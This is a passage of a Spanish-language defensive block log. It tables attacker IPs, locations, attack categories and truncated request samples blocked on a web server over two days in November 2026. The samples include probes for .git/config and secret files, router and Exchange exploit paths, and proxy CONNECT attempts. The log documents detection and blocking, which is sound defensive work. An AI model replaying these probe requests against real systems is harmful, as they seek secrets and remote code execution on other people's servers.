| 49 | United States (San Antonio) | `40.119.45.95` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 20:09:39` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | Canada (Vancouver) | `79.127.254.133` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 19:40:34` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | United States (Chicago) | `185.180.141.4` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 19:29:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | United States (Chicago) | `185.180.141.3` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 19:29:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | The Netherlands (Amsterdam) | `45.156.128.67` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 18:49:56` | 1 | `\x16\x03\x01\x00\x9D\x01\x00\x00\x99\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 54 | The Netherlands (Amsterdam) | `45.156.128.68` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 18:49:56` | 1 | `\x16\x03\x01\x05\xBF\x01\x00\x05\xBB\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 55 | The Netherlands (Amsterdam) | `45.156.128.91` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 18:32:42` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | The Netherlands (Amsterdam) | `45.156.128.92` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 18:32:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | United States (Santa Clara) | `147.185.132.70` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 17:15:49` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | Philippines (General Santos) | `103.208.89.91` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 16:48:00` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 59 | The Netherlands (Amsterdam) | `185.226.197.112` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 16:38:15` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | The Netherlands (Amsterdam) | `185.226.197.113` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 16:38:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | China (Kunming) | `116.55.72.18` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 15:58:57` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 62 | United States (Chicago) | `45.156.129.187` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 15:46:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | United States (Phoenix) | `4.148.240.176` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 15:45:23` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | Belgium (Brussels) | `104.199.31.254` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 14:51:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United Kingdom (London) | `160.187.22.20` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 14:47:51` | 1 | `POST /gena.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | United States (Boydton) | `172.172.162.167` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 14:10:22` | 1 | `GET /owa/auth/x.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (San Antonio) | `40.124.121.90` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 13:53:09` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (Ashburn) | `52.207.254.80` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 13:28:30` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | United States (Ashburn) | `3.85.20.230` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 13:27:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | United States (Ashburn) | `3.92.62.11` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 13:24:08` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United States (Pleasanton) | `184.105.247.254` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 13:00:06` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\x87\xF...` | Bloqueado (`DROP` + `444`) |
| 72 | United States (Boydton) | `20.106.186.245` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 12:24:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United States (Phoenix) | `20.169.91.49` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 11:17:17` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 74 | United States (Phoenix) | `20.163.58.220` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 10:47:11` | 1 | `GET /manager/text/list HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | The Netherlands (Amsterdam) | `45.156.128.15` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 10:13:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | United States (Cedar Knolls) | `172.104.11.51` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 09:46:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | Slovenia (Ljubljana) | `102.220.161.119` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-21 09:42:51` | 1 | `CONNECT 102.220.161.119:80 HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 78 | United States (Des Moines) | `74.249.178.104` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 09:07:13` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | United Kingdom (City of London) | `188.240.59.16` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 08:48:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | United Kingdom (City of London) | `5.226.140.14` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 08:48:08` | 1 | `\x00\x0E8\x11\x95T\xCF\x12~\xB5\x07\x00\x00\x...` | Bloqueado (`DROP` + `444`) |
| 81 | United Kingdom (City of London) | `188.240.59.23` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 08:48:08` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03T...` | Bloqueado (`DROP` + `444`) |
| 82 | United Kingdom (City of London) | `31.14.254.45` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 08:48:08` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03u...` | Bloqueado (`DROP` + `444`) |
| 83 | Germany (Frankfurt am Main) | `193.124.20.252` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 08:47:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | Germany (Berlin) | `194.187.176.194` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 07:45:26` | 1 | `GET /rest/applinks/1.0/manifest HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Des Moines) | `20.118.27.165` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 07:40:05` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | United States (Richardson) | `66.228.53.204` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 06:56:52` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 87 | United States (Gunnison) | `74.82.47.2` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 06:23:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | Indonesia (Indramayu) | `103.158.121.4` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 06:20:07` | 1 | `GET /admin/config.php HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 89 | United Kingdom (City of London) | `193.176.29.14` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 04:45:19` | 1 | `<policy-file-request/>\x00` | Bloqueado (`DROP` + `444`) |
| 90 | United Kingdom (City of London) | `81.19.219.201` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 04:45:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | United Kingdom (City of London) | `31.14.254.38` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 04:45:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 92 | United Kingdom (City of London) | `5.226.140.36` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 04:45:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | United Kingdom (City of London) | `37.10.113.215` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 04:45:19` | 1 | `AMQP\x00\x00\x09\x01` | Bloqueado (`DROP` + `444`) |
| 94 | Venezuela (Caracas) | `181.208.230.20` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 04:18:56` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 95 | United States (Boydton) | `20.51.204.107` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 03:31:51` | 1 | `GET /manager/html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 96 | India (Shivamogga) | `117.232.5.181` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 03:12:33` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 97 | Belgium (Brussels) | `35.206.183.116` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 03:09:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 98 | United States (Chicago) | `193.239.237.237` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 02:31:45` | 1 | `GET /meta HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 99 | India (Guwahati) | `117.238.104.123` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 01:58:37` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 100 | United States (Santa Clara) | `205.210.31.85` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 01:16:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 101 | United Kingdom (City of London) | `31.14.254.36` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:26:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 102 | United Kingdom (City of London) | `193.32.209.227` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:26:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 103 | United Kingdom (City of London) | `185.216.145.167` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:26:00` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 104 | United Kingdom (City of London) | `194.50.235.138` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:26:00` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-20 (90 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Canada (Montreal) | `34.47.2.133` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-20 12:31:35` | 558 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | United States (Salt Lake City) | `34.185.91.186` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-20 15:17:23` | 277 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | France (Paris) | `34.155.80.172` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-20 08:38:12` | 277 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | Singapore (Singapore) | `150.107.36.102` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 20:58:31` | 58 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | Taiwan (Taipei) | `128.14.236.41` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-20 10:10:30` | 11 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | Italy (Iesi) | `82.190.250.190` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 10:27:49` | 10 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | France (Massy) | `216.180.246.141` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 04:25:28` | 7 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 8 | Russia (Irkutsk) | `90.188.246.226` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 22:25:04` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Ann Arbor) | `66.132.195.93` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 05:57:23` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | Netherlands (Groningen) | `34.158.126.30` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-20 16:55:59` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | Netherlands (Groningen) | `34.13.169.98` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-20 14:18:22` | 4 | `GET /media/system/js/core.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | United States (Ann Arbor) | `66.132.195.79` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 10:46:41` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | Russia (Moscow) | `80.76.42.17` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 08:20:14` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | United States (Clifton) | `138.197.15.3` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 08:05:10` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | Netherlands (Groningen) | `34.3.90.189` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 05:49:21` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | Netherlands (Groningen) | `35.214.159.172` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 05:35:55` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | Netherlands (Groningen) | `35.214.128.172` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 05:26:40` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | Netherlands (Groningen) | `34.3.92.249` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 05:12:24` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | United States (North Bergen) | `167.99.13.19` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 03:15:15` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | Russia (Moscow) | `62.3.58.172` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 22:47:30` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | United States (Ashburn) | `3.223.154.19` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 19:55:11` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | Germany (Frankfurt am Main) | `167.99.245.67` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 18:41:44` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Singapore (Singapore) | `47.237.31.39` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 13:18:04` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | Netherlands (Groningen) | `34.1.230.34` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 05:24:23` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 25 | United States (Council Bluffs) | `34.60.215.4` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 22:53:00` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | Germany (Frankfurt am Main) | `47.254.130.236` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 19:37:47` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 27 | Poland (Warsaw) | `87.251.64.126` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 18:44:42` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | United States (Kirkland) | `165.140.238.132` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-20 17:16:59` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | The Netherlands (Eygelshoven) | `45.74.28.156` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 17:12:41` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | United States (Cedar Knolls) | `66.228.40.100` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 11:05:59` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | United States (Cedar Knolls) | `172.104.11.46` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 10:59:50` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | The Netherlands (Eygelshoven) | `45.74.28.191` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 08:54:04` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | United States (Cedar Knolls) | `45.33.80.243` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 08:41:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | The Netherlands (Eygelshoven) | `176.65.149.236` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 07:17:54` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | Sweden (Stockholm) | `45.198.224.76` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 07:08:37` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | The Netherlands (Amsterdam) | `86.54.31.34` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 06:32:59` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | United States (Denver) | `36.255.97.39` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 06:13:06` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | Germany (Augsburg) | `77.90.185.244` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 03:49:26` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | Belgium (Brussels) | `35.206.140.36` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-20 03:23:35` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | The Netherlands (Eygelshoven) | `45.74.28.169` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 01:13:57` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United Kingdom (City of London) | `193.32.209.226` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 23:53:58` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x032...` | Bloqueado (`DROP` + `444`) |
| 42 | United Kingdom (City of London) | `193.176.29.15` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 23:53:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | United Kingdom (London) | `213.166.84.37` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 23:53:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | United Kingdom (City of London) | `217.146.80.99` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 23:53:48` | 1 | `\x00\x0E8z8\xEA\x99\x82\x06\x9EU\x00\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 45 | United Kingdom (City of London) | `81.19.219.207` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 23:53:48` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 46 | Germany (Frankfurt am Main) | `69.5.169.33` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 23:53:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | United States (Boydton) | `74.235.188.17` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 23:17:32` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 48 | United States (Los Angeles) | `185.28.119.106` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 21:40:56` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | United States (Boydton) | `20.55.38.37` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 20:51:59` | 1 | `GET /ecp/Current/exporttool/microsoft.exchang...` | Bloqueado (`DROP` + `444`) |
| 50 | United States (Ashburn) | `98.94.208.88` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 19:55:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | Bulgaria (Sofia) | `94.236.129.239` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 19:50:07` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 52 | United States (Phoenix) | `4.148.240.238` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 19:43:52` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | The Netherlands (Amsterdam) | `45.156.128.49` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 19:25:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | Venezuela (Caracas) | `200.8.207.28` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 17:55:21` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 55 | The Netherlands (Amsterdam) | `45.156.87.63` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 17:37:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | United States (Chicago) | `45.156.129.206` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 17:31:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | Belgium (Brussels) | `34.14.75.75` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 17:18:15` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (Piscataway) | `45.63.4.69` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 17:12:45` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | United States (Phoenix) | `172.182.88.13` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 17:11:35` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | China (Beijing) | `115.191.37.26` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 17:07:58` | 1 | `POST /GponForm/diag_Form?images/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | United States (Los Angeles) | `192.3.163.147` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-20 14:32:23` | 1 | `CONNECT ip.ifconfig.dpdns.org:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | United States (Phoenix) | `20.14.94.100` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 14:29:21` | 1 | `GET /autodiscover/autodiscover.json?@zdi/Powe...` | Bloqueado (`DROP` + `444`) |
| 63 | United States (Boydton) | `172.178.84.168` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 14:04:39` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 64 | United States (Ashburn) | `3.87.216.125` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 13:26:41` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United States (Ashburn) | `13.218.174.37` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 13:24:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | United States (Ashburn) | `3.90.56.29` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 13:24:17` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Dallas) | `92.118.39.92` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-20 13:23:43` | 1 | `PROPFIND / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | China (Guangzhou) | `120.196.180.150` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 13:17:29` | 1 | `GET /boaform/admin/formLogin?username=adminis...` | Bloqueado (`DROP` + `444`) |
| 69 | Brazil (Santa Maria) | `170.238.158.61` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 12:56:26` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 70 | United States (Pleasanton) | `184.105.247.195` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-20 12:49:35` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\xCA\xB...` | Bloqueado (`DROP` + `444`) |
| 71 | South Africa (Johannesburg) | `105.184.194.174` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 12:40:54` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 72 | United States (San Antonio) | `20.64.98.221` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 12:26:53` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
